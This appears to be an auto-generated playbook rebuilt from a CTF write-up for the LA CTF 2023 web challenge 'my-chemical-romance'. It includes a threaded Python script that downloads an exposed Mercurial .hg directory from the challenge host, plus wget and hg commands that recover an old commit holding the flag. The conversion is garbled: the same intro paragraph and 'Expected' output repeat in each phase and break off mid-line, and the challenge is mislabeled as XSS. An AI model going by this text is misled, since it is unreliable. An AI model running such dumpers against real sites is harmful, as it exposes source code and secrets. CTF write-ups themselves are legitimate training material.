# my-chemical-romance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06F6EBE8B000489B`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2023/Web/my-chemical-romance/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2023/Web/my-chemical-romance/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** LA CTF 2023
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★★★★★★★☆ 104 solves / 439 points

## Concept

Overall difficulty for me (From 1-10 stars): ★★★★★★★★★☆ 104 solves / 439 points

## Objective

Reproduce the documented solution for my-chemical-romance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- After the CTF

## Tools

curl, wget, python, file, git

## Phases

### enumeration: Enumeration

Home page: A "My Chemical Romance" fanpage, cool. In here, we see 5 "My Chemical Romance"'s YouTube music video. Hmm... It seems empty. What if I go to a non-existence page? A custom 404 page? However, our supplied path did NOT reflected to the page. So, no XSS, CSTI/SSTI or other client-side vulnerability in here. After fumbling around, I found that the web application accept HEAD method: Wait. "Source-Control-Management-Type: Mercurial-SCM"?? I never heard this before. Let's google that: Hmm..

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|16:27:08(HKT)]
└> hg clone https://my-chemical-romance.lac.tf/
abort: empty destination path is not valid
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.11|14:47:01(HKT)]
└> curl -I https://my-chemical-romance.lac.tf/  
HTTP/1.1 200 OK
Server: nginx/1.23.2
Date: Sat, 11 Feb 2023 06:48:13 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1976
Connection: keep-alive
Content-Disposition: inline; filename=index.html
Last-Modified: Fri, 10 Feb 2023 23:25:52 GMT
Cache-Control: no-cache
ETag: "1676071552.0-1976-1075513058"
Source-Control-Management-Type: Mercurial-SCM
...
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|17:50:28(HKT)]
└> python3 dumper.py
[+] Found valid file: .hg/00changelog.i
[+] Found valid file: .hg/cache/branch2-served
[+] Found valid file: .hg/dirstate
[+] Found valid file: .hg/last-message.txt
[+] Found valid file: .hg/requires
[+] Found valid file: .hg/store/00changelog.i
[+] Found valid file: .hg/store/00manifest.i
[+] Found valid file: .hg/store/fncache
[+] Found valid file: .hg/store/phaseroots
[+] Found valid file: .hg/store/undo
[+] Found valid file: .hg/store/undo.phaseroots
[+] Found valid file: .hg/store/requires
[+] Found valid file: .hg/undo.bookmarks
[+] Found valid file: .hg/undo.branch
[+] Found valid

### enumeration: Enumeration (command 2)

Home page: A "My Chemical Romance" fanpage, cool. In here, we see 5 "My Chemical Romance"'s YouTube music video. Hmm... It seems empty. What if I go to a non-existence page? A custom 404 page? However, our supplied path did NOT reflected to the page. So, no XSS, CSTI/SSTI or other client-side vulnerability in here. After fumbling around, I found that the web application accept HEAD method: Wait. "Source-Control-Management-Type: Mercurial-SCM"?? I never heard this before. Let's google that: Hmm..

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
import os

def download(URL, file):
    requestResult = requests.get(URL + file)

    if 'Error 404: Page Not Found' not in requestResult.text:
        print(f'[+] Found valid file: {file}')
        
        with open(file, 'wb') as fd:
            fd.write(requestResult.text.encode('utf-8'))

def main():
    listFiles = [
        '.hg/00changelog.i',
        '.hg/branch',
        '.hg/cache/branch2-served',
        '.hg/cache/branchheads-served',
        '.hg/cache/checkisexec',
        '.hg/cache/checklink',
        '.hg/cache/checklink-target',
        '.hg/cache/checknoexec',
        '.hg/dirstate',
        '.hg/hgrc',
        '.hg/last-message.txt',
        '.hg/requires',
        '.hg/store',
        '.hg/store/00changelog.i',
        '.hg/store/00manifest.i',
        '.hg/store/fncache',
        '.hg/store/phaseroots',
        '.hg/store/undo',
        '.hg/store/undo.phaseroots',
        '.hg/store/requires',
        '.hg/undo.bookmarks',
        '.hg/undo.branch',
        '.hg/undo.desc',
        '.hg/undo.dirstate',
        '.hgignore'
    ]

    URL = 'https://my-chemical-romance.lac.tf/'

    if not os.path.exists('.hg'):
        os.makedirs('.hg')
        os.makedirs('.hg/cache')
        os.makedirs('.hg/store')
        os.makedirs('.hg/wcache')

    for file in listFiles:
        thread = Thread(target=download, args=(URL, file))
        thread.start()
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.11|14:47:01(HKT)]
└> curl -I https://my-chemical-romance.lac.tf/  
HTTP/1.1 200 OK
Server: nginx/1.23.2
Date: Sat, 11 Feb 2023 06:48:13 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1976
Connection: keep-alive
Content-Disposition: inline; filename=index.html
Last-Modified: Fri, 10 Feb 2023 23:25:52 GMT
Cache-Control: no-cache
ETag: "1676071552.0-1976-1075513058"
Source-Control-Management-Type: Mercurial-SCM
...
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|17:50:28(HKT)]
└> python3 dumper.py
[+] Found valid file: .hg/00changelog.i
[+] Found valid file: .hg/cache/branch2-served
[+] Found valid file: .hg/dirstate
[+] Found valid file: .hg/last-message.txt
[+] Found valid file: .hg/requires
[+] Found valid file: .hg/store/00changelog.i
[+] Found valid file: .hg/store/00manifest.i
[+] Found valid file: .hg/store/fncache
[+] Found valid file: .hg/store/phaseroots
[+] Found valid file: .hg/store/undo
[+] Found valid file: .hg/store/undo.phaseroots
[+] Found valid file: .hg/store/requires
[+] Found valid file: .hg/undo.bookmarks
[+] Found valid file: .hg/undo.branch
[+] Found valid

### enumeration: Enumeration (command 3)

Home page: A "My Chemical Romance" fanpage, cool. In here, we see 5 "My Chemical Romance"'s YouTube music video. Hmm... It seems empty. What if I go to a non-existence page? A custom 404 page? However, our supplied path did NOT reflected to the page. So, no XSS, CSTI/SSTI or other client-side vulnerability in here. After fumbling around, I found that the web application accept HEAD method: Wait. "Source-Control-Management-Type: Mercurial-SCM"?? I never heard this before. Let's google that: Hmm..

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|17:50:58(HKT)]
└> cat .hg/last-message.txt
Decided to keep my favorite song a secret :D
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.11|14:47:01(HKT)]
└> curl -I https://my-chemical-romance.lac.tf/  
HTTP/1.1 200 OK
Server: nginx/1.23.2
Date: Sat, 11 Feb 2023 06:48:13 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1976
Connection: keep-alive
Content-Disposition: inline; filename=index.html
Last-Modified: Fri, 10 Feb 2023 23:25:52 GMT
Cache-Control: no-cache
ETag: "1676071552.0-1976-1075513058"
Source-Control-Management-Type: Mercurial-SCM
...
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|17:50:28(HKT)]
└> python3 dumper.py
[+] Found valid file: .hg/00changelog.i
[+] Found valid file: .hg/cache/branch2-served
[+] Found valid file: .hg/dirstate
[+] Found valid file: .hg/last-message.txt
[+] Found valid file: .hg/requires
[+] Found valid file: .hg/store/00changelog.i
[+] Found valid file: .hg/store/00manifest.i
[+] Found valid file: .hg/store/fncache
[+] Found valid file: .hg/store/phaseroots
[+] Found valid file: .hg/store/undo
[+] Found valid file: .hg/store/undo.phaseroots
[+] Found valid file: .hg/store/requires
[+] Found valid file: .hg/undo.bookmarks
[+] Found valid file: .hg/undo.branch
[+] Found valid

### analysis: After the CTF

Now, this is a really weird quirk in Mercurial SCM. From this challenge's author -- bliutech: So the file we had to look for was .hg/store/data/gerardway2001.py.i! That way, we can finally checkout to the first commit: We found the flag! After the CTF has finished, I also reviewed my hg clone error output:* Wait... "empty destination path"??? Did I just miss that for the entire CTF?!! Umm... Gosh darn it! Anyway, we should able to get the flag by using checkout: We found the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|16:27:08(HKT)]
└> hg clone https://my-chemical-romance.lac.tf/
abort: empty destination path is not valid
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance/.hg/store/data)-[2023.02.13|17:17:44(HKT)]
└> wget https://my-chemical-romance.lac.tf/.hg/store/data/gerard__way2001.py.i
[...]
...
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance/.hg/store/data)-[2023.02.13|17:22:21(HKT)]
└> hg checkout 2445227b04cd
file 'gerard_way2001.py' was deleted in local [working copy] but was modified in other [destination].
You can use (c)hanged version, leave (d)eleted, or leave (u)nresolved.
What do you want to do? c
updating [====================================================================================>] 2/2 01sfile 'static/index.html' was deleted in local [working copy] but was modified in other [destination].
You can use (c)hanged version, leave (d)eleted, or leave (u)nresolved.
What do you want to do? c
0 files updated, 2 files merged, 0 files removed, 0 files unresolved                                     
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance/.hg/store/data)-[2023.02.13|17:22:56(HKT)]
└> cat ../../../gerard_way2001.py 
from flask import Flask, send_from_directory, Response

app = Flask(__name__)

# FLAG: <REDACTED_FLAG>
...
┌[si

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2023/Web/my-chemical-romance/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2023/Web/my-chemical-romance/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
